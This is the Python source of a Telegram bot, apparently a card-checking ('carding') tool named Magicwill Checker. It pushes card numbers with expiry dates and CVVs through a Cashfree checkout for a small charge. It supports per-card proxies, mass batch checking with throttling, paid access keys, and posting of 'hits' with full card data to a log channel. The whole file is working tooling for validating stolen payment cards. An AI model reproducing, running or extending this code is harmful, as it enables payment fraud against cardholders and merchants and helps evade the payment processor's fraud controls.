import os
import sys
import io
import time
import json
import uuid
import logging
from typing import Dict, Optional, Tuple, Set
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, ContextTypes, filters
from cashfree_checkout import CashfreeCheckout, Card

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
logger = logging.getLogger("cashfree-bot")

# ==================== CONFIG ====================
OWNER_ID = 8853626697
DEFAULT_LINK = os.getenv("CASHFREE_LINK", "payme_ranthambore")
DEFAULT_AMOUNT = os.getenv("CASHFREE_AMOUNT", "1.00")
CARD_DELAY = int(os.getenv("CARD_DELAY", "15"))
MAX_RETRIES = int(os.getenv("MAX_RETRIES", "2"))
RETRY_DELAY = int(os.getenv("RETRY_DELAY", "20"))
LOG_CHANNEL = os.getenv("LOG_CHANNEL_ID", "")  # channel id for hit logs
BOT_USERNAME = os.getenv("BOT_USERNAME", "")   # set via @BotFather

# ==================== STATE ====================
STATE_FILE = "bot_state.json"
AUTHORIZED_USERS: Set[int] = {OWNER_ID}
ACTIVE_KEYS: Dict[str, Optional[int]] = {}   # key -> user_id (None = unused)
user_proxies: Dict[int, Optional[str]] = {}


def load_state() -> None:
    """Load authorized users, keys, and proxies from disk so access persists across restarts."""
    global AUTHORIZED_USERS, ACTIVE_KEYS, user_proxies
    try:
        with open(STATE_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        AUTHORIZED_USERS = set(data.get("authorized_users", [OWNER_ID]))
        ACTIVE_KEYS = {k: (v if v else None) for k, v in data.get("active_keys", {}).items()}
        user_proxies = {int(k): v for k, v in data.get("user_proxies", {}).items()}
        logger.info(f"Loaded state: {len(AUTHORIZED_USERS)} users, {len(ACTIVE_KEYS)} keys")
    except (FileNotFoundError, json.JSONDecodeError, KeyError):
        logger.info("No existing state file, starting fresh")


def save_state() -> None:
    """Persist authorized users, keys, and proxies to disk."""
    data = {
        "authorized_users": list(AUTHORIZED_USERS),
        "active_keys": ACTIVE_KEYS,
        "user_proxies": {str(k): v for k, v in user_proxies.items()},
    }
    with open(STATE_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)


# ==================== HELPERS ====================

def is_authorized(uid: int) -> bool:
    return uid in AUTHORIZED_USERS


def parse_card(text: str) -> Tuple[Optional[Card], Optional[str]]:
    text = text.strip()
    parts = text.replace("|", " ").split()
    if len(parts) == 4:
        try:
            return Card(*parts), None
        except Exception:
            return None, None
    if len(parts) == 5:
        try:
            return Card(*parts[:4]), parts[4]
        except Exception:
            return None, None
    return None, None


def parse_cards(text: str):
    results = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        card, proxy = parse_card(line)
        results.append((line, card, proxy))
    return results


def format_result(card_raw: str, result: Dict, card_bin: Optional[Dict] = None) -> str:
    msg = result.get("response", {}).get("message", {})
    txn_status = msg.get("txnStatus", "N/A")
    txn_message = msg.get("message", "N/A")
    amount = msg.get("txnAmount", "N/A")

    verdict = get_verdict_label(txn_status)

    digits = card_raw.replace("|", "").replace(" ", "")
    masked = digits[:6] + "*" * max(0, len(digits) - 10) + digits[-4:]

    # BIN info
    bin_info = "N/A"
    bank = "N/A"
    country = "N/A"
    if card_bin:
        scheme = card_bin.get("scheme", "N/A")
        card_type = card_bin.get("type", "N/A")
        bin_info = f"{scheme.upper()} - {card_type.upper()}"
        bank = card_bin.get("bankName", "N/A")
        country = card_bin.get("countryCode", "N/A")

    # Price in INR (₹)
    price_display = f"₹{amount}" if amount != "N/A" else "₹N/A"

    # 3DS ACS link if authentication required
    acs_link = ""
    if txn_status == "AUTHENTICATION_REQUIRED":
        acs_link = f"\n🔗 3DS Link: {msg.get('acs_url', 'ACS authentication required')}"

    verdict_emoji = {
        "CHARGED": "✅",
        "DECLINED": "❌",
        "3D REQUIRED": "⚠️",
        "CANCELLED": "🚫",
        "USER_DROPPED": "🚶",
        "NO RESULT": "❓",
        "ERROR": "💥",
        "PENDING": "⏳",
        "VOID": "⚪",
        "NOT_ATTEMPTED": "⚪",
        "FLAGGED": "🚩",
    }.get(verdict, "❓")

    return (
        f"⚡️ 𝐌𝐀𝐆𝐈𝐂𝐖𝐈𝐋𝐋 𝐂𝐇𝐄𝐂𝐊𝐄𝐑 ⚡️\n\n"
        f"{verdict_emoji} {verdict}\n\n"
        f"💳 CC : {card_raw}\n"
        f"🛒 Gateway : Cashfree\n"
        f"📝 Response: {txn_status} — {txn_message}\n"
        f"💵 Price   : {price_display}\n\n"
        f"💳 BIN Info: {bin_info}\n"
        f"🏦 Bank: {bank}\n"
        f"🌐 Country: {country}"
        f"{acs_link}\n\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"📬 Made by Riyadh (https://t.me/+s2ZgK-N5I6o5ZDg1)"
    )


def run_flow(link: str, card: Card, amount: str, proxy: Optional[str] = None) -> Tuple[Dict, Optional[Dict]]:
    old_stdout = sys.stdout
    sys.stdout = io.StringIO()
    try:
        flow = CashfreeCheckout(link, card, amount, verbose=False, json_only=True)
        if proxy:
            flow.http.proxies = {"http": proxy, "https": proxy}
        result = flow.run()
    finally:
        sys.stdout = old_stdout
    card_bin = flow.card_bin if hasattr(flow, 'card_bin') else {}
    return result, card_bin


def is_terminal_result(result: Dict) -> bool:
    """Only txn_status matters — transport status is ignored for verdict."""
    txn_status = result.get("response", {}).get("message", {}).get("txnStatus", "")
    return txn_status in ("SUCCESS", "FAILED", "CANCELLED", "USER_DROPPED")


def get_3ds_link(result: Dict) -> str:
    """Extract ACS challenge link from the flow result if present."""
    # Check authorization data for redirect link
    # result comes from run_with_retries which returns flow.run() result
    # The flow object isn't accessible here, so check result for any acs data
    auth_data = result.get("response", {}).get("acs_link", "")
    if auth_data:
        return auth_data
    return ""


def get_verdict_label(txn_status: str) -> str:
    """Return verdict label based purely on txn_status."""
    mapping = {
        "SUCCESS": "CHARGED",
        "FAILED": "DECLINED",
        "CANCELLED": "CANCELLED",
        "USER_DROPPED": "USER_DROPPED",
        "AUTHENTICATION_REQUIRED": "3D REQUIRED",
        "NO_RESULT": "NO RESULT",
        "ERROR": "ERROR",
        "PENDING": "PENDING",
        "VOID": "VOID",
        "NOT_ATTEMPTED": "NOT_ATTEMPTED",
        "FLAGGED": "FLAGGED",
    }
    return mapping.get(txn_status, txn_status or "UNKNOWN")


async def run_with_retries(link: str, card: Card, amount: str,
                           proxy: Optional[str] = None) -> Tuple[Dict, Optional[Dict]]:
    last_result = None
    last_card_bin = None
    for attempt in range(MAX_RETRIES + 1):
        try:
            result, card_bin = run_flow(link, card, amount, proxy)
        except Exception as exc:
            logger.exception("Flow error on attempt %d", attempt + 1)
            if attempt < MAX_RETRIES:
                time.sleep(RETRY_DELAY)
                continue
            return {"status": "ERROR", "response": {
                "message": {"txnStatus": "ERROR", "message": str(exc)}
            }}, None

        last_result = result
        last_card_bin = card_bin

        txn_status = result.get("response", {}).get("message", {}).get("txnStatus", "")

        # Terminal states — return immediately
        if txn_status in ("SUCCESS", "FAILED", "CANCELLED", "USER_DROPPED"):
            return result, card_bin

        # AUTHENTICATION_REQUIRED — show ACS link, can't complete inline
        if txn_status == "AUTHENTICATION_REQUIRED":
            return result, card_bin

        # NO_RESULT / PENDING — retry
        if attempt < MAX_RETRIES:
            time.sleep(RETRY_DELAY)

    return last_result or {"status": "NO_RESULT", "response": {
        "message": {"txnStatus": "NO_RESULT", "message": "No terminal result after retries"}
    }}, last_card_bin


def user_identity(update: Update) -> str:
    user = update.effective_user
    name = user.full_name or user.first_name or "Unknown"
    if user.username:
        return f"@{user.username} ({name})"
    return name


async def send_hit_log(context: ContextTypes.DEFAULT_TYPE, card_raw: str,
                       result: Dict, user_id: int, user_name: str,
                       card_bin: Optional[Dict] = None):
    if not LOG_CHANNEL:
        return
    try:
        msg = result.get("response", {}).get("message", {})
        txn_status = msg.get("txnStatus", "N/A")
        txn_message = msg.get("message", "N/A")
        txn_amount = msg.get("txnAmount", "N/A")

        bin_info = "N/A"
        bank = "N/A"
        country = "N/A"
        if card_bin:
            scheme = card_bin.get("scheme", "N/A")
            card_type = card_bin.get("type", "N/A")
            bin_info = f"{scheme.upper()} - {card_type.upper()}"
            bank = card_bin.get("bankName", "N/A")
            country = card_bin.get("countryCode", "N/A")

        verdict = get_verdict_label(txn_status)

        price_display = f"₹{txn_amount}" if txn_amount != "N/A" else "₹N/A"

        verdict_emoji = {
            "CHARGED": "✅",
            "DECLINED": "❌",
            "3D REQUIRED": "⚠️",
            "CANCELLED": "🚫",
            "USER_DROPPED": "🚶",
            "NO RESULT": "❓",
            "ERROR": "💥",
            "PENDING": "⏳",
            "VOID": "⚪",
            "NOT_ATTEMPTED": "⚪",
            "FLAGGED": "🚩",
        }.get(verdict, "❓")

        acs_link = ""
        if txn_status == "AUTHENTICATION_REQUIRED":
            acs_link = f"\n🔗 3DS Link: {msg.get('acs_url', 'ACS authentication required')}"

        text = (
            f"⚡️ 𝐌𝐀𝐆𝐈𝐂𝐖𝐈𝐋𝐋 𝐂𝐇𝐄𝐂𝐊𝐄𝐑 ⚡️\n\n"
            f"{verdict_emoji} {verdict}\n\n"
            f"💳 CC : {card_raw}\n"
            f"🛒 Gateway : Cashfree\n"
            f"📝 Response: {txn_status} — {txn_message}\n"
            f"💵 Price   : {price_display}\n\n"
            f"💳 BIN Info: {bin_info}\n"
            f"🏦 Bank: {bank}\n"
            f"🌐 Country: {country}"
            f"{acs_link}\n\n"
            f"━━━━━━━━━━━━━━━━━━━\n"
            f"📬 User: {user_name} ({user_id})\n"
            f"🤖 Made by Riyadh (https://t.me/+s2ZgK-N5I6o5ZDg1)"
        )
        await context.bot.send_message(chat_id=LOG_CHANNEL, text=text)
    except Exception as exc:
        logger.exception("Failed to send hit log to channel: %s", exc)


# ==================== HANDLERS ====================

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_authorized(uid):
        await update.message.reply_text(
            "🔒 Access restricted.\n"
            "Contact the owner to get a key, then use `/redeem KEY` to join."
        )
        return

    await update.message.reply_text(
        "👋 Welcome to Cashfree Checker Bot!\n\n"
        "Send a card:\n`CC|MM|YY|CVV`\n\n"
        "With proxy:\n`CC|MM|YY|CVV|http://user:pass@host:port`\n\n"
        "Commands:\n"
        "• `/charge CARD [proxy] [link] [amount]` — single check\n"
        "• `/setproxy http://host:port` — set default proxy\n"
        "• `/mass` — paste multiple cards (one per line) for batch check\n"
        f"Default link: {DEFAULT_LINK}  Amount: {DEFAULT_AMOUNT}  "
        f"Delay: {CARD_DELAY}s  Retries: {MAX_RETRIES}"
    )


async def charge(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_authorized(uid):
        await update.message.reply_text("🔒 You are not authorized. Contact the owner for a key.")
        return

    args = context.args
    if not args:
        await update.message.reply_text("Usage: /charge CC|MM|YY|CVV [proxy] [link] [amount]")
        return

    card, proxy = parse_card(args[0])
    if not card:
        await update.message.reply_text("Invalid card format. Use: CC|MM|YY|CVV|proxy")
        return

    remaining = args[1:]
    link = remaining[0] if len(remaining) > 0 else DEFAULT_LINK
    amount = remaining[1] if len(remaining) > 1 else DEFAULT_AMOUNT

    proxy = proxy or user_proxies.get(uid)

    await update.message.reply_text("🔄 Checking card, please wait...")

    result, card_bin = await run_with_retries(link, card, amount, proxy)
    await update.message.reply_text(format_result(args[0], result, card_bin))

    # Log hits to channel
    txn_status = result.get("response", {}).get("message", {}).get("txnStatus", "")
    if txn_status in ("SUCCESS", "FAILED", "CANCELLED", "USER_DROPPED"):
        await send_hit_log(context, args[0], result, uid, user_identity(update), card_bin)


async def setproxy(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_authorized(uid):
        await update.message.reply_text("🔒 Not authorized.")
        return

    args = context.args
    if not args:
        current = user_proxies.get(uid)
        await update.message.reply_text(
            f"Current proxy: {current or 'none'}\n"
            f"Usage: /setproxy http://user:pass@host:port\n"
            f"Usage: /setproxy clear"
        )
        return

    if args[0].lower() == "clear":
        user_proxies[uid] = None
        await update.message.reply_text("✅ Proxy cleared.")
        return

    user_proxies[uid] = args[0]
    await update.message.reply_text(f"✅ Proxy set: {args[0]}")


async def genkey(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid != OWNER_ID:
        await update.message.reply_text("🔒 Owner only command.")
        return

    key = str(uuid.uuid4())[:8].upper()
    ACTIVE_KEYS[key] = None
    save_state()
    await update.message.reply_text(
        f"🔑 Key generated: {key}\n"
        f"Tell the user to redeem it with: /redeem {key}"
    )


async def redeem(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    args = context.args
    if not args:
        await update.message.reply_text("Usage: /redeem KEY")
        return

    key = args[0].upper()
    if key not in ACTIVE_KEYS:
        await update.message.reply_text("❌ Invalid or expired key.")
        return

    if ACTIVE_KEYS[key] is not None:
        await update.message.reply_text("❌ Key already used.")
        return

    ACTIVE_KEYS[key] = uid
    AUTHORIZED_USERS.add(uid)
    save_state()
    await update.message.reply_text("✅ Access granted! You can now use the bot.")


async def stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid != OWNER_ID:
        await update.message.reply_text("🔒 Owner only command.")
        return

    total_users = len(AUTHORIZED_USERS)
    total_keys = len(ACTIVE_KEYS)
    used_keys = sum(1 for v in ACTIVE_KEYS.values() if v is not None)
    unused_keys = total_keys - used_keys

    await update.message.reply_text(
        f"📊 Owner Stats\n\n"
        f"Total authorized users: {total_users}\n"
        f"Total keys: {total_keys}\n"
        f"Used keys: {used_keys}\n"
        f"Unused keys: {unused_keys}"
    )


async def mass(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_authorized(uid):
        await update.message.reply_text("🔒 Not authorized.")
        return

    text = (update.message.text or "").strip()
    if text.startswith("/mass"):
        text = text[5:].strip()

    cards = parse_cards(text)
    if not cards:
        await update.message.reply_text(
            "Usage: /mass\n"
            "CC|MM|YY|CVV\n"
            "CC|MM|YY|CVV|http://proxy:port\n"
            "...\n\n"
            "Each line can have its own proxy. Without proxy, uses your /setproxy default."
        )
        return

    default_proxy = user_proxies.get(uid)
    total = len(cards)
    await update.message.reply_text(
        f"📦 Mass check started: {total} card(s), {CARD_DELAY}s delay between each, "
        f"{MAX_RETRIES} retries.\n"
        f"Default proxy: `{default_proxy or 'none'}`\n"
        f"Processing one at a time..."
    )

    done = 0
    failed = 0
    auth_required = 0
    results_text = []

    for idx, (raw, card, proxy) in enumerate(cards, start=1):
        if card is None:
            results_text.append(f"⚠️ `{raw}` — invalid format, skipped")
            failed += 1
            continue

        effective_proxy = proxy or default_proxy
        await update.message.reply_text(
            f"[{idx}/{total}] Checking `{raw[:6]}******{raw[-4:]}`..."
            + (f" via proxy" if effective_proxy else "")
        )

        try:
            result, card_bin = await run_with_retries(DEFAULT_LINK, card, DEFAULT_AMOUNT, effective_proxy)
            results_text.append(format_result(raw, result, card_bin))

            status = result.get("status", "UNKNOWN")
            txn_status = result.get("response", {}).get("message", {}).get("txnStatus", "")

            if txn_status == "AUTHENTICATION_REQUIRED":
                auth_required += 1
            elif is_terminal_result(result):
                done += 1
                await send_hit_log(context, raw, result, uid, user_identity(update), card_bin)
            else:
                failed += 1
        except Exception as exc:
            logger.exception("Mass check error on card %s", raw)
            results_text.append(f"❌ `{raw[:6]}******{raw[-4:]}` — Error: {exc}")
            failed += 1

        if idx < total:
            await update.message.reply_text(f"⏳ Waiting {CARD_DELAY}s before next card...")
            time.sleep(CARD_DELAY)

    summary = (
        f"📊 Mass Check Complete\n"
        f"Total: {total} | Completed: {done} | 3DS2 (needs user): {auth_required} | "
        f"Failed/No Result: {failed}\n\n"
    )
    full_msg = summary + "\n".join(results_text)
    for i in range(0, len(full_msg), 4000):
        await update.message.reply_text(full_msg[i:i+4000])


async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_authorized(uid):
        await update.message.reply_text(
            "🔒 Access restricted.\n"
            "Contact the owner to get a key, then use `/redeem KEY` to join."
        )
        return

    text = (update.message.text or "").strip()
    card, proxy = parse_card(text)
    if card:
        class FakeArgs:
            def __init__(self, a):
                self._a = a
            def __getitem__(self, i):
                return self._a[i]
            def __len__(self):
                return len(self._a)
        context.args = FakeArgs([text])
        await charge(update, context)
        return

    lines = [l.strip() for l in text.splitlines() if l.strip()]
    if len(lines) > 1:
        all_valid = True
        for l in lines:
            c, _ = parse_card(l)
            if c is None:
                all_valid = False
                break
        if all_valid:
            await update.message.reply_text(
                "Multiple cards detected. Use `/mass` to batch check them:\n"
                "/mass\n" + "\n".join(lines)
            )
            return


def main():
    load_state()
    token = os.getenv("TELEGRAM_BOT_TOKEN")
    if not token:
        print("TELEGRAM_BOT_TOKEN not set", file=sys.stderr)
        return

    app = Application.builder().token(token).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("charge", charge))
    app.add_handler(CommandHandler("setproxy", setproxy))
    app.add_handler(CommandHandler("genkey", genkey))
    app.add_handler(CommandHandler("redeem", redeem))
    app.add_handler(CommandHandler("stats", stats))
    app.add_handler(CommandHandler("mass", mass))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))

    logger.info("Bot is running...")
    app.run_polling()


if __name__ == "__main__":
    main()
